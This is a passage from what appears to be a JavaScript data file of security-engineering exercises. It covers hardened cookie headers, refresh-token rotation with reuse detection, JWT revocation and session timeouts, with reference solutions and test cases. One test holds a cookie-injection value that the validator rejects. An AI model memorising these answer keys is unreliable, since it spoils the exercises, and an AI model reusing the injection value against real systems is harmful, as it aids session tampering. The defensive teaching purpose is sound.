          question: "Does <code>HttpOnly</code> stop an attacker who already has XSS on your domain from making authenticated API calls?",
          whatInterviewerExpects: "No—<code>HttpOnly</code> stops raw token exfiltration (persistence outside the browser), but an active XSS script can still execute <code>fetch(\"/api/transfer\", { credentials: \"include\" })</code> inside the victim browser session.",
          trapToAvoid: "Saying <code>HttpOnly</code> completely neutralizes XSS impact.",
          modelAnswer: "<p><code>HttpOnly</code> prevents XSS from reading and exfiltrating the long-lived token to an attacker server, turning permanent account takeover into temporary in-browser execution while the tab stays open. You still need strict XSS prevention (encoding + CSP) and step-up MFA for sensitive actions.</p>"
        }
      ],
      problemStatement: `<p>Implement <code>buildHardenedCookieHeader(name, value, options)</code>.</p>
<ul>
  <li><code>options</code>: <code>{ maxAgeSec: number, sameSite: 'Strict'|'Lax'|'None', hostPrefix?: boolean, domain?: string, path?: string }</code>.</li>
  <li>Sanitize/reject if <code>name</code> or <code>value</code> contains semicolons, newlines, or whitespace (return <code>{ ok: false, error: 'INVALID_COOKIE_TOKEN', header: null }</code>).</li>
  <li>If <code>options.hostPrefix === true</code>: require <code>!options.domain</code> and <code>(options.path === undefined || options.path === '/')</code> (else return <code>{ ok: false, error: 'HOST_PREFIX_VIOLATION', header: null }</code>), and prefix name with <code>'__Host-'</code> (unless already prefixed).</li>
  <li>Always emit <code>HttpOnly</code> and <code>Secure</code>, plus <code>Path=&lt;path || '/'&gt;</code>, <code>Max-Age=&lt;maxAgeSec&gt;</code>, <code>SameSite=&lt;sameSite&gt;</code>, and optional <code>Domain=&lt;domain&gt;</code> (only if non-hostPrefix).</li>
</ul>
<p>Return <code>{ ok: true, error: null, header }</code> joined by <code>'; '</code>.</p>`,
      functionName: 'buildHardenedCookieHeader',
      starterCode: `/**
 * @param {string} name
 * @param {string} value
 * @param {{ maxAgeSec: number, sameSite: 'Strict'|'Lax'|'None', hostPrefix?: boolean, domain?: string, path?: string }} options
 */
function buildHardenedCookieHeader(name, value, options) {
  // Implement RFC 6265bis hardened Set-Cookie builder with __Host- invariant checks
}`,
      referenceSolution: `function buildHardenedCookieHeader(name, value, options) {
  if (
    !name || !value ||
    /[\\s;\\r\\n]/.test(name) ||
    /[\\s;\\r\\n]/.test(value)
  ) {
    return { ok: false, error: 'INVALID_COOKIE_TOKEN', header: null };
  }

  const path = options.path !== undefined ? options.path : '/';
  if (options.hostPrefix) {
    if (options.domain || path !== '/') {
      return { ok: false, error: 'HOST_PREFIX_VIOLATION', header: null };
    }
  }

  const finalName = options.hostPrefix && !name.startsWith('__Host-')
    ? '__Host-' + name
    : name;

  const parts = [
    finalName + '=' + value,
    'Path=' + path,
    'Max-Age=' + options.maxAgeSec,
    'HttpOnly',
    'Secure',
    'SameSite=' + options.sameSite
  ];
  if (options.domain && !options.hostPrefix) {
    parts.push('Domain=' + options.domain);
  }

  return { ok: true, error: null, header: parts.join('; ') };
}`,
      hints: [
        'Reject CRLF/semicolon cookie-injection characters matching <code>/[\\s;\\r\\n]/</code>.',
        'Enforce RFC 6265bis <code>__Host-</code> rules: no <code>Domain</code> attribute and strictly <code>Path=/</code>.'
      ],
      tests: [
        {
          description: 'Builds RFC-compliant __Host- HttpOnly Secure SameSite=Strict Set-Cookie header',
          input: ['sid', 'tok_abc123', { maxAgeSec: 900, sameSite: 'Strict', hostPrefix: true }],
          expected: {
            ok: true,
            error: null,
            header: '__Host-sid=tok_abc123; Path=/; Max-Age=900; HttpOnly; Secure; SameSite=Strict'
          }
        },
        {
          description: 'Rejects __Host- prefix violation when Domain or non-root Path is passed',
          input: ['sid', 'tok', { maxAgeSec: 900, sameSite: 'Lax', hostPrefix: true, domain: 'app.nexus.io' }],
          expected: { ok: false, error: 'HOST_PREFIX_VIOLATION', header: null }
        },
        {
          description: 'Blocks CRLF/semicolon cookie injection attempts',
          input: ['sid', 'abc; Admin=true', { maxAgeSec: 60, sameSite: 'Strict', hostPrefix: false }],
          expected: { ok: false, error: 'INVALID_COOKIE_TOKEN', header: null }
        }
      ]
    },
    {
      id: 'sec-13',
      title: 'Refresh Token Rotation & Replay Reuse Family Revocation',
      tier: 'Tier 2: Stateless JWT, Session Hardening & Token Lifecycle',
      difficulty: 'Hard',
      xp: 200,
      conceptExplanation: `<h4>Detecting Refresh Token Theft Automatically</h4>
<p>Short-lived Access Tokens (5–15 min) pair with long-lived Refresh Tokens (7–30 days). If an attacker steals a Refresh Token, **Refresh Token Rotation with Reuse Detection** (OAuth 2.0 Security Best Current Practice) turns one-time use into an automatic intrusion alarm:</p>
<ol>
  <li>Every refresh token belongs to a <code>familyId</code> and carries a state <code>ACTIVE | USED | REVOKED</code>.</li>
  <li>When presented cleanly while <code>ACTIVE</code>: mark the old token <code>USED</code> and mint a fresh successor token in the <em>same</em> <code>familyId</code>.</li>
  <li><strong>Reuse Alarm:</strong> If an already-<code>USED</code> token is presented again—meaning either the thief replayed an old token OR the legitimate user refreshed after the thief did—<strong>immediately revoke every token in that entire <code>familyId</code></strong> so both sessions are killed and forced to re-authenticate!</li>
</ol>`,
      mendixRosetta: {
        title: 'Mendix Equivalent: OIDC Refresh Token Family Storage in PostgreSQL/Redis',
        explanation: 'Default stateless refresh tokens cannot detect silent theft. Persisting refresh token families in PostgreSQL/Redis with one-time rotation revokes the entire session tree the instant a replay occurs.'
      },
      interviewQuestion: {
        targetFirms: 'Auth0, Okta, AuthZed, Stripe',
        question: 'How does Refresh Token Rotation with Reuse Detection detect token theft, and what is the UX race condition hazard in SPAs?',
        whatInterviewerExpects: 'Explaining token family lineage + marking used tokens + nuclear family revocation on reuse, AND noting the parallel-tab race condition (two browser tabs refreshing concurrently) solved via a 5-second grace window or broadcast lock.',
        trapToAvoid: 'Deleting old refresh tokens immediately upon rotation instead of keeping them marked `USED` (if deleted, you cannot distinguish a stolen replay from an unknown/expired token!).',
        modelAnswer: '<p>Each login session spawns a <code>familyId</code>. Each refresh marks the old token <code>USED</code> (never deleted prematurely!) and issues a new token in that family. If an attacker (or victim after attacker) replays a <code>USED</code> token, the server detects replay and revokes the entire <code>familyId</code>, forcing re-login. In multi-tab React SPAs, simultaneous mounts can race two refreshes—mitigated via Web Locks / <code>BroadcastChannel</code> or a brief idempotent grace period.</p>'
      },
      beginnerGuide: [
        "<h4>Why Refresh Token Rotation &amp; Reuse Detection Exist</h4>",
        "<p>Access tokens expire quickly (5–15 minutes) so if one leaks, the damage window is short. To keep users logged in for days without re-typing passwords, apps issue a long-lived <strong>Refresh Token</strong>. But what if a hacker silently steals that Refresh Token from a victim's device? Without rotation, both the victim and hacker silently keep refreshing for weeks undetected!</p>",
        "<h4>Real-World Attacks Stopped by Family Revocation</h4>",
        "<p><strong>Refresh Token Rotation (OAuth 2.0 Security BCP)</strong> turns every refresh token into a single-use tripwire. Every refresh marks the old token <code>USED</code> and issues a brand-new child token in the same family. The moment either the victim or attacker tries to replay an already-<code>USED</code> token, the server detects the clash and nukes the entire session family—kicking the thief out immediately!</p>",
        "<h4>Step-by-Step Mental Model</h4>",
        "<ol>",
        "  <li><strong>Assign a <code>familyId</code> on login:</strong> Track every refresh token with <code>familyId</code>, <code>used</code> boolean, <code>revoked</code> boolean, and <code>expiresAt</code>.</li>",
        "  <li><strong>On valid unused token:</strong> Atomically mark it <code>used = true</code> (do NOT delete it!) and issue a fresh token sharing the same <code>familyId</code>.</li>",
        "  <li><strong>On replay of a <code>used</code> token:</strong> Sound the alarm—set <code>revoked = true</code> on ALL tokens sharing that <code>familyId</code> and return <code>401 REUSE_DETECTED</code>.</li>",
        "  <li><strong>Handle multi-tab concurrency safely:</strong> Use atomic DB updates (<code>WHERE used = false</code>) and optionally a brief 3–5 second grace/lock in SPAs so two browser tabs refreshing together don't falsely lock the user out.</li>",
        "</ol>"
      ].join('\n'),
      mendixComparison: {
        inMendix: "Mendix OIDC Marketplace modules store tokens in persistent database entities (often overwriting a single <code>RefreshToken</code> string). Upgrading that pattern to a <code>RefreshTokenFamily</code> entity with <code>IsUsed</code> and <code>IsRevoked</code> flags lets Mendix detect OAuth replay attacks automatically.",
        inFullStack: "Full-stack BFFs store refresh token hashes inside Redis/PostgreSQL keyed by <code>familyId</code> using atomic Lua/SQL compare-and-swap transitions so concurrent replays reliably trigger family-wide revocation.",
        mentalBridge: "Never delete a rotated refresh token—mark it <code>USED</code> so it acts as a silent burglar alarm if anyone ever tries to spend it a second time."
      },
      realtimeExample: {
        title: "NexusTrade Atomic Redis Refresh Token Rotation",
        scenario: "When NexusTrade React tabs call <code>POST /auth/refresh</code>, the BFF atomically rotates the refresh token in PostgreSQL inside a transaction, immediately revoking the entire family on replay.",
        code: [
          "export async function handleRefreshEndpoint(db, presentedHash, nextHash) {",
          "  return db.tx(async (t) => {",
          "    const row = await t.oneOrNone(",
          "      'SELECT id, family_id, used, revoked, expires_at FROM refresh_tokens WHERE token_hash = $1 FOR UPDATE',",
          "      [presentedHash]",
          "    );",
          "    if (!row || row.revoked || row.expires_at < new Date()) {",
          "      throw new Error('REFRESH_DENIED');",
          "    }",
          "    if (row.used) {",
          "      // Replay alarm: revoke every token in this login family immediately",
          "      await t.none('UPDATE refresh_tokens SET revoked = TRUE WHERE family_id = $1', [row.family_id]);",
          "      throw new Error('REFRESH_REUSE_FAMILY_REVOKED');",
          "    }",
          "    await t.none('UPDATE refresh_tokens SET used = TRUE WHERE id = $1', [row.id]);",
          "    await t.none(",
          "      'INSERT INTO refresh_tokens (token_hash, family_id, expires_at) VALUES ($1, $2, NOW() + interval \\'14 days\\')',",
          "      [nextHash, row.family_id]",
          "    );",
          "    return { status: 'ROTATED', familyId: row.family_id };",
          "  });",
          "}"
        ].join('\n'),
        walkthrough: "The <code>FOR UPDATE</code> row lock serializes concurrent refresh calls for the same token hash: the first request marks it <code>used = TRUE</code> and issues <code>nextHash</code>, while any second replay sees <code>row.used === true</code> and revokes the entire <code>family_id</code>."
      },
      interviewQuestions: [
        {
          targetFirms: "Auth0, Okta, AuthZed, Stripe",
          question: "How does Refresh Token Rotation with Reuse Detection detect token theft, and what is the UX race condition hazard in SPAs?",
          whatInterviewerExpects: "Explaining token family lineage + marking used tokens + nuclear family revocation on reuse, AND noting the parallel-tab race condition (two browser tabs refreshing concurrently) solved via a 5-second grace window or broadcast lock.",
          trapToAvoid: "Deleting old refresh tokens immediately upon rotation instead of keeping them marked `USED` (if deleted, you cannot distinguish a stolen replay from an unknown/expired token!).",
          modelAnswer: "<p>Each login session spawns a <code>familyId</code>. Each refresh marks the old token <code>USED</code> (never deleted prematurely!) and issues a new token in that family. If an attacker (or victim after attacker) replays a <code>USED</code> token, the server detects replay and revokes the entire <code>familyId</code>, forcing re-login. In multi-tab React SPAs, simultaneous mounts can race two refreshes—mitigated via Web Locks / <code>BroadcastChannel</code> or a brief idempotent grace period.</p>"
        },
        {
          targetFirms: "Auth0, Okta, Stripe",
          question: "If an attacker steals a refresh token and rotates it BEFORE the legitimate user refreshes, what happens next?",
          whatInterviewerExpects: "The attacker holds the active child token briefly, but the moment the legitimate user's browser next refreshes with its now-<code>USED</code> parent token, reuse detection trips and revokes the whole family—terminating the attacker's active refresh lineage too!",
          trapToAvoid: "Thinking reuse detection only catches the attacker if the user refreshes first.",
          modelAnswer: "<p>Whichever party refreshes second inevitably presents an already-<code>USED</code> token. Even if the thief rotates first, the victim's browser still holds the old token and will present it on its next refresh—immediately triggering family-wide revocation, locking out the thief's stolen lineage, and prompting the legitimate user to re-authenticate.</p>"
        },
        {
          targetFirms: "Vercel, Figma",
          question: "How do you prevent false-positive family revocations when 5 React components mount simultaneously across 2 browser tabs and all hit <code>/auth/refresh</code>?",
          whatInterviewerExpects: "Coordinating refreshes client-side via <code>navigator.locks</code> / single-flight Promise + <code>BroadcastChannel</code>, and/or keeping a tiny server-side idempotency grace window (e.g., 5s) returning the already-minted child only on identical device fingerprint.",
          trapToAvoid: "Allowing every parallel tab to fire uncoordinated refresh calls against strict one-time rotation.",
          modelAnswer: "<p>Combine client-side single-flight locking (<code>navigator.locks</code> across tabs + shared in-flight Promise inside a tab) with a careful server grace policy or BFF-side deduplication so legitimate simultaneous network retries don't trigger accidental lockouts.</p>"
        }
      ],
      problemStatement: `<p>Implement <code>rotateRefreshToken(tokenStore, presentedId, nextTokenId, nowMs)</code>.</p>
<ul>
  <li><code>tokenStore</code>: <code>{ [tokenId]: { familyId: string, userId: string, status: 'ACTIVE'|'USED'|'REVOKED', expiresAtMs: number } }</code></li>
</ul>
<p>Behavior (without mutating input <code>tokenStore</code>):</p>
<ol>
  <li>If <code>presentedId</code> does not exist → return <code>{ status: 'INVALID_TOKEN', newTokenId: null, revokedFamilyId: null, tokenStore }</code>.</li>
  <li>If token <code>status === 'REVOKED'</code> → return <code>{ status: 'FAMILY_ALREADY_REVOKED', newTokenId: null, revokedFamilyId: tok.familyId, tokenStore }</code>.</li>
  <li>If token <code>status === 'USED'</code> (<strong>REUSE ATTACK!</strong>): mark EVERY token sharing <code>tok.familyId</code> as <code>'REVOKED'</code> and return <code>{ status: 'REUSE_DETECTED_FAMILY_REVOKED', newTokenId: null, revokedFamilyId: tok.familyId, tokenStore: updated }</code>!</li>
  <li>If <code>nowMs &gt; tok.expiresAtMs</code> → return <code>{ status: 'EXPIRED', newTokenId: null, revokedFamilyId: null, tokenStore }</code>.</li>
  <li>Otherwise: mark <code>presentedId</code> as <code>'USED'</code>, insert <code>nextTokenId</code> with <code>{ familyId: tok.familyId, userId: tok.userId, status: 'ACTIVE', expiresAtMs: tok.expiresAtMs }</code>, and return <code>{ status: 'ROTATED', newTokenId: nextTokenId, revokedFamilyId: null, tokenStore: updated }</code>.</li>
</ol>`,
      functionName: 'rotateRefreshToken',
      starterCode: `/**
 * @param {Object} tokenStore
 * @param {string} presentedId
 * @param {string} nextTokenId
 * @param {number} nowMs
 */
function rotateRefreshToken(tokenStore, presentedId, nextTokenId, nowMs) {
  // Implement OAuth 2.0 Refresh Token Rotation with Reuse Family Revocation
}`,
      referenceSolution: `function rotateRefreshToken(tokenStore, presentedId, nextTokenId, nowMs) {
  const store = {};
  for (const k of Object.keys(tokenStore)) {
    store[k] = { ...tokenStore[k] };
  }

  const tok = store[presentedId];
  if (!tok) {
    return { status: 'INVALID_TOKEN', newTokenId: null, revokedFamilyId: null, tokenStore: store };
  }
  if (tok.status === 'REVOKED') {
    return { status: 'FAMILY_ALREADY_REVOKED', newTokenId: null, revokedFamilyId: tok.familyId, tokenStore: store };
  }
  if (tok.status === 'USED') {
    for (const id of Object.keys(store)) {
      if (store[id].familyId === tok.familyId) {
        store[id].status = 'REVOKED';
      }
    }
    return {
      status: 'REUSE_DETECTED_FAMILY_REVOKED',
      newTokenId: null,
      revokedFamilyId: tok.familyId,
      tokenStore: store
    };
  }
  if (nowMs > tok.expiresAtMs) {
    return { status: 'EXPIRED', newTokenId: null, revokedFamilyId: null, tokenStore: store };
  }

  tok.status = 'USED';
  store[nextTokenId] = {
    familyId: tok.familyId,
    userId: tok.userId,
    status: 'ACTIVE',
    expiresAtMs: tok.expiresAtMs
  };

  return {
    status: 'ROTATED',
    newTokenId: nextTokenId,
    revokedFamilyId: null,
    tokenStore: store
  };
}`,
      hints: [
        'Keep rotated tokens in <code>tokenStore</code> marked <code>USED</code>—if you deleted them, replay detection would be impossible.',
        'When <code>tok.status === "USED"</code>, loop over all entries in <code>store</code> and set <code>status = "REVOKED"</code> for every sibling in the same <code>familyId</code>.'
      ],
      tests: [
        {
          description: 'Rotates active refresh token cleanly and marks predecessor USED',
          input: [
            { rt1: { familyId: 'fam-A', userId: 'u1', status: 'ACTIVE', expiresAtMs: 5000 } },
            'rt1',
            'rt2',
            1000
          ],
          expected: {
            status: 'ROTATED',
            newTokenId: 'rt2',
            revokedFamilyId: null,
            tokenStore: {
              rt1: { familyId: 'fam-A', userId: 'u1', status: 'USED', expiresAtMs: 5000 },
              rt2: { familyId: 'fam-A', userId: 'u1', status: 'ACTIVE', expiresAtMs: 5000 }
            }
          }
        },
        {
          description: 'Revokes entire family when stolen USED token rt1 is replayed',
          input: [
            {
              rt1: { familyId: 'fam-A', userId: 'u1', status: 'USED', expiresAtMs: 5000 },
              rt2: { familyId: 'fam-A', userId: 'u1', status: 'ACTIVE', expiresAtMs: 5000 },
              other: { familyId: 'fam-B', userId: 'u2', status: 'ACTIVE', expiresAtMs: 5000 }
            },
            'rt1',
            'rt3',
            2000
          ],
          expected: {
            status: 'REUSE_DETECTED_FAMILY_REVOKED',
            newTokenId: null,
            revokedFamilyId: 'fam-A',
            tokenStore: {
              rt1: { familyId: 'fam-A', userId: 'u1', status: 'REVOKED', expiresAtMs: 5000 },
              rt2: { familyId: 'fam-A', userId: 'u1', status: 'REVOKED', expiresAtMs: 5000 },
              other: { familyId: 'fam-B', userId: 'u2', status: 'ACTIVE', expiresAtMs: 5000 }
            }
          }
        },
        {
          description: 'Rejects expired ACTIVE token cleanly without minting successor',
          input: [
            { rt1: { familyId: 'fam-A', userId: 'u1', status: 'ACTIVE', expiresAtMs: 1000 } },
            'rt1',
            'rt2',
            2000
          ],
          expected: {
            status: 'EXPIRED',
            newTokenId: null,
            revokedFamilyId: null,
            tokenStore: { rt1: { familyId: 'fam-A', userId: 'u1', status: 'ACTIVE', expiresAtMs: 1000 } }
          }
        }
      ]
    },
    {
      id: 'sec-14',
      title: 'Hybrid JWT Revocation (`jti` Denylist + Global User Epoch)',
      tier: 'Tier 2: Stateless JWT, Session Hardening & Token Lifecycle',
      difficulty: 'Intermediate',
      xp: 150,
      conceptExplanation: `<h4>Solving Stateless JWT's Biggest Flaw: Instant Logout &amp; Password Reset Revocation</h4>
<p>Pure stateless JWTs cannot be revoked before <code>exp</code> expires—so an attacker holding a stolen 15-minute JWT keeps access even after the victim clicks "Log Out Everywhere" or resets their password!</p>
<p><strong>Hybrid Revocation Pattern:</strong></p>
<ol>
  <li><strong>Per-Token <code>jti</code> Denylist (Redis TTL = remaining token lifetime):</strong> Revokes individual logged-out JWTs without storing millions of expired keys forever.</li>
  <li><strong>Per-User <code>revokedBeforeSec</code> Timestamp:</strong> On password reset or account compromise, set <code>user_revoked_before[sub] = nowSec</code> in Redis. Any JWT with <code>iat &lt; user_revoked_before[sub]</code> is instantly rejected across all devices in one O(1) key write!</li>
</ol>`,
      mendixRosetta: {
        title: 'Mendix Equivalent: Invalidating System.Session vs Stateless JWT Revocation',
        explanation: 'Mendix stateful System.Session logs out immediately when deleted from database. Stateless JWT APIs achieve identical instant logout and password-reset invalidation via Redis jti denylists + user.revokedBefore timestamps.'
      },
      interviewQuestion: {
        targetFirms: 'Amazon, Stripe, Uber, Atlassian',
        question: 'How do you implement "Log out of all devices" and immediate password-reset token invalidation when using stateless JWT access tokens?',
        whatInterviewerExpects: 'Short-lived access TTL (5–15 min) + Redis `jti` denylist with TTL matching `exp - now` for single logout + per-user `tokensValidAfter` (`iat >= revokedBefore`) epoch timestamp for global password-reset invalidation.',
        trapToAvoid: 'Saying "you cannot revoke JWTs at all, just wait for them to expire" or proposing storing every issued JWT in Postgres forever.',
        modelAnswer: '<p>We keep Access Token TTL short (5–15 min) and combine two lightweight Redis checks: (1) for single-session logout, store the token\'s <code>jti</code> in a Redis denylist with <code>EX = exp - nowSec</code> so entries auto-expire; (2) for password reset or "sign out all devices", store a single per-user timestamp <code>tokensValidAfter[userId] = nowSec</code> and reject any token whose <code>iat &lt; tokensValidAfter</code>.</p>'
      },
      beginnerGuide: [
        "<h4>Why Hybrid JWT Revocation Exists</h4>",
        "<p>Stateless JWTs have one glaring weakness: once signed with a 15-minute expiration, the server cannot \"un-sign\" a token floating around on the internet. If a user clicks <strong>\"Log Out\"</strong> or <strong>\"Reset Password\"</strong> after their laptop is stolen, pure stateless JWTs keep letting the thief make API calls until the 15 minutes run out!</p>",
        "<h4>Real-World Impact Without Revocation</h4>",
        "<p>In incident response, waiting even 10 minutes after revoking a fired employee or resetting a hijacked account leaves an open window for wire transfers or data exports. Conversely, storing every issued JWT in a giant SQL table defeats the entire speed benefit of stateless JWTs.</p>",
        "<h4>Step-by-Step Mental Model</h4>",
        "<ol>",
        "  <li><strong>Short access TTL (5–15 min):</strong> Keeps revocation state tiny because entries expire quickly.</li>",
        "  <li><strong>Single-session logout via <code>jti</code> denylist:</strong> When a user logs out of one browser, write only that token's unique <code>jti</code> into Redis with TTL = <code>exp - now</code>.</li>",
        "  <li><strong>Global \"Log Out Everywhere\" via User Epoch:</strong> On password reset or account compromise, set a single per-user timestamp <code>revokedBefore = nowSec</code>.</li>",
        "  <li><strong>Fail-closed check:</strong> Reject any token if <code>claims.jti</code> is in the denylist OR <code>claims.iat &lt; userRevokedBefore</code>.</li>",
        "</ol>"
      ].join('\n'),
      mendixComparison: {
        inMendix: "Mendix uses stateful <code>System.Session</code> database rows: deleting a user's session rows logs them out everywhere immediately, at the cost of a database lookup on every request.",
        inFullStack: "Full-stack Zero-Trust gateways combine fast stateless signature checks with an in-memory/Redis lookup of tiny <code>jti</code> denylist keys and a cached per-user <code>tokensValidAfter</code> epoch—achieving sub-millisecond instant revocation.",
        mentalBridge: "You do not need an allowlist of every active token to make JWTs revocable—you only need a tiny, auto-expiring denylist of logged-out <code>jti</code>s plus one timestamp per user for global reset."
      },
      realtimeExample: {
        title: "NexusTrade Redis Hybrid JWT Revocation Guard",
        scenario: "When a NexusTrade trader changes their password or triggers \"Revoke All Sessions\", the auth service updates a single Redis hash key and pipelines <code>jti</code> + epoch checks on incoming API calls.",
        code: [
          "export async function checkJwtRevocation(redis, claims) {",
          "  const [isJtiRevoked, revokedBeforeRaw] = await redis",
          "    .multi()",
          "    .exists(`denylist:jti:${claims.jti}`)",
          "    .get(`user:revoked_before:${claims.sub}`)",
          "    .exec();",
          "",
          "  if (isJtiRevoked[1] === 1) {",
          "    return { allowed: false, reason: 'JTI_REVOKED' };",
          "  }",
          "  const revokedBefore = Number(revokedBeforeRaw[1] || 0);",
          "  if (claims.iat < revokedBefore) {",
          "    return { allowed: false, reason: 'USER_EPOCH_REVOKED' };",
          "  }",
          "  return { allowed: true };",
          "}"
        ].join('\n'),
        walkthrough: "Using a Redis <code>multi()</code> pipeline executes both the <code>jti</code> check and the per-user epoch check in one single network round trip (&lt;1ms), preserving stateless speed while guaranteeing instant logout and password-reset invalidation."
      },
      interviewQuestions: [
        {
          targetFirms: "Amazon, Stripe, Uber, Atlassian",
          question: "How do you implement \"Log out of all devices\" and immediate password-reset token invalidation when using stateless JWT access tokens?",
          whatInterviewerExpects: "Short-lived access TTL (5–15 min) + Redis `jti` denylist with TTL matching `exp - now` for single logout + per-user `tokensValidAfter` (`iat >= revokedBefore`) epoch timestamp for global password-reset invalidation.",
          trapToAvoid: "Saying \"you cannot revoke JWTs at all, just wait for them to expire\" or proposing storing every issued JWT in Postgres forever.",
          modelAnswer: "<p>We keep Access Token TTL short (5–15 min) and combine two lightweight Redis checks: (1) for single-session logout, store the token's <code>jti</code> in a Redis denylist with <code>EX = exp - nowSec</code> so entries auto-expire; (2) for password reset or \"sign out all devices\", store a single per-user timestamp <code>tokensValidAfter[userId] = nowSec</code> and reject any token whose <code>iat &lt; tokensValidAfter</code>.</p>"
        },
        {
          targetFirms: "Amazon, Stripe, Uber",
          question: "If Redis becomes temporarily unreachable, should your JWT revocation middleware fail-open or fail-closed?",
          whatInterviewerExpects: "Financial/high-security mutations (transfers, admin actions) MUST fail closed (503/401) so revoked attackers cannot slip through during a Redis outage; low-risk public/read routes might have explicit SLA fallback policies.",
          trapToAvoid: "Wrapping Redis revocation checks in <code>try { ... } catch { return true; }</code> (lets an attacker DDoS Redis to bypass revocation!).",
          modelAnswer: "<p>Security controls must <strong>fail closed</strong> by default: catching a Redis timeout and letting all JWTs pass turns a cache outage or targeted Redis slowdown into a complete revocation bypass. Keep Redis multi-AZ with fast sub-10ms timeouts and reject sensitive mutations if revocation state cannot be confirmed.</p>"
        },
        {
          targetFirms: "Atlassian, Datadog",
          question: "What subtle edge case occurs if a user resets their password at <code>t = 1700000100</code> and logs back in 500 milliseconds later within the same Unix second?",
          whatInterviewerExpects: "If both <code>revokedBefore</code> and the new token <code>iat</code> equal <code>1700000100</code>, using <code>&lt;=</code> would mistakenly reject the brand-new token! Use strict <code>iat &lt; revokedBefore</code> (or sub-second precision / setting <code>revokedBefore = nowSec</code> while minting new tokens with <code>iat >= revokedBefore</code>).",
          trapToAvoid: "Writing <code>claims.iat &lt;= revokedBefore</code> and accidentally invalidating tokens minted in the same second as password reset.",
          modelAnswer: "<p>Using <code>claims.iat &lt;= revokedBefore</code> will reject a brand-new login token issued within the same Unix second as the password reset! Always use strict <code>claims.iat &lt; revokedBefore</code> (or millisecond epochs) so tokens minted at or after the reset remain valid.</p>"
        }
      ],
      problemStatement: `<p>Implement <code>authorizeJwtClaimsWithRevocation(claims, revocationState, nowSec)</code>.</p>
<ul>
  <li><code>claims</code>: <code>{ sub: string, jti: string, iat: number, exp: number }</code> (assume signature already verified).</li>
  <li><code>revocationState</code>: <code>{ denylistJtis: Object&lt;string, number&gt;, userRevokedBeforeSec: Object&lt;string, number&gt; }</code> (where <code>denylistJtis[jti]</code> is the expiry epoch of that denylist entry).</li>
</ul>
<p>Check in order:</p>
<ol>
  <li>If <code>nowSec &gt; claims.exp</code> → <code>{ allowed: false, reason: 'EXPIRED' }</code>.</li>
  <li>If <code>claims.jti</code> exists in <code>denylistJtis</code> and <code>denylistJtis[claims.jti] &gt;= nowSec</code> (or simply exists as active revocation) → <code>{ allowed: false, reason: 'JTI_REVOKED' }</code>.</li>
  <li>If <code>userRevokedBeforeSec[claims.sub] !== undefined &amp;&amp; claims.iat &lt; userRevokedBeforeSec[claims.sub]</code> → <code>{ allowed: false, reason: 'USER_EPOCH_REVOKED' }</code>.</li>
  <li>Otherwise → <code>{ allowed: true, reason: 'VALID' }</code>.</li>
</ol>`,
      functionName: 'authorizeJwtClaimsWithRevocation',
      starterCode: `/**
 * @param {{ sub: string, jti: string, iat: number, exp: number }} claims
 * @param {{ denylistJtis: Object<string, number>, userRevokedBeforeSec: Object<string, number> }} revocationState
 * @param {number} nowSec
 */
function authorizeJwtClaimsWithRevocation(claims, revocationState, nowSec) {
  // Implement hybrid jti denylist + user password-reset epoch revocation check
}`,
      referenceSolution: `function authorizeJwtClaimsWithRevocation(claims, revocationState, nowSec) {
  if (nowSec > claims.exp) {
    return { allowed: false, reason: 'EXPIRED' };
  }

  const denylist = (revocationState && revocationState.denylistJtis) || {};
  if (
    Object.prototype.hasOwnProperty.call(denylist, claims.jti) &&
    denylist[claims.jti] >= nowSec
  ) {
    return { allowed: false, reason: 'JTI_REVOKED' };
  }

  const userEpochs = (revocationState && revocationState.userRevokedBeforeSec) || {};
  if (
    Object.prototype.hasOwnProperty.call(userEpochs, claims.sub) &&
    claims.iat < userEpochs[claims.sub]
  ) {
    return { allowed: false, reason: 'USER_EPOCH_REVOKED' };
  }

  return { allowed: true, reason: 'VALID' };
}`,
      hints: [
        'Use <code>Object.prototype.hasOwnProperty.call</code> when checking dictionary keys.',
        'Note that tokens minted AFTER a password reset (<code>claims.iat >= userRevokedBeforeSec[claims.sub]</code>) must pass!'
      ],
      tests: [
        {
          description: 'Blocks token listed in active Redis jti denylist',
          input: [
            { sub: 'u1', jti: 'j-logout', iat: 1000, exp: 1900 },
            { denylistJtis: { 'j-logout': 1900 }, userRevokedBeforeSec: {} },
            1200
          ],
          expected: { allowed: false, reason: 'JTI_REVOKED' }
        },
        {
          description: 'Blocks older tokens minted before password reset while allowing post-reset token',
          input: [
            { sub: 'u1', jti: 'j-old', iat: 1000, exp: 1900 },
            { denylistJtis: {}, userRevokedBeforeSec: { u1: 1100 } },
            1200
          ],
          expected: { allowed: false, reason: 'USER_EPOCH_REVOKED' }
        },
        {
          description: 'Allows newly minted token after password reset epoch',
          input: [
            { sub: 'u1', jti: 'j-new', iat: 1150, exp: 2050 },
            { denylistJtis: {}, userRevokedBeforeSec: { u1: 1100 } },
            1200
          ],
          expected: { allowed: true, reason: 'VALID' }
        }
      ]
    },
    {
      id: 'sec-15',
      title: 'Idle Timeout vs Absolute Session Lifetime Enforcer',
      tier: 'Tier 2: Stateless JWT, Session Hardening & Token Lifecycle',
      difficulty: 'Beginner',
      xp: 125,
      conceptExplanation: `<h4>OWASP Session Timeout Dual Bounds</h4>
<p>Sliding idle timeouts alone allow an attacker who scripts a background ping every 10 minutes to stay logged in <em>forever</em>! Conversely, an absolute timeout alone fails to log out an unattended workstation quickly.</p>
<p><strong>OWASP Session Management Standard:</strong> Enforce BOTH bounds concurrently:</p>
<ul>
  <li><strong>Idle Timeout (<code>maxIdleMs</code>):</strong> Revokes session if <code>(nowMs - lastActivityMs) &gt; maxIdleMs</code> (e.g., 15 min for banking).</li>
  <li><strong>Absolute Timeout (<code>maxAbsoluteMs</code>):</strong> Hard upper cap from <code>createdAtMs</code> (e.g., 8–12 hours) regardless of continuous activity: <code>(nowMs - createdAtMs) &gt; maxAbsoluteMs</code>!</li>
</ul>`,
      mendixRosetta: {
        title: 'Mendix Equivalent: SessionTimeout vs Absolute Max Session Age',
        explanation: 'Mendix SessionTimeout settings only enforce idle inactivity (extended by client keep-alive polls!). Banking apps add an explicit AbsoluteSessionEnd timestamp checked on every microflow request.'
      },
      interviewQuestion: {
        targetFirms: 'Goldman Sachs, JP Morgan GCC, Visa, PayPal',
        question: 'Why must enterprise financial apps enforce both an Idle Timeout and an Absolute Session Lifetime?',
        whatInterviewerExpects: 'Idle timeout closes abandoned browser tabs; Absolute lifetime prevents infinite session hijacking via periodic keep-alive heartbeats and forces periodic fresh authentication.',
        trapToAvoid: 'Assuming sliding expiration on every request is sufficient security.',
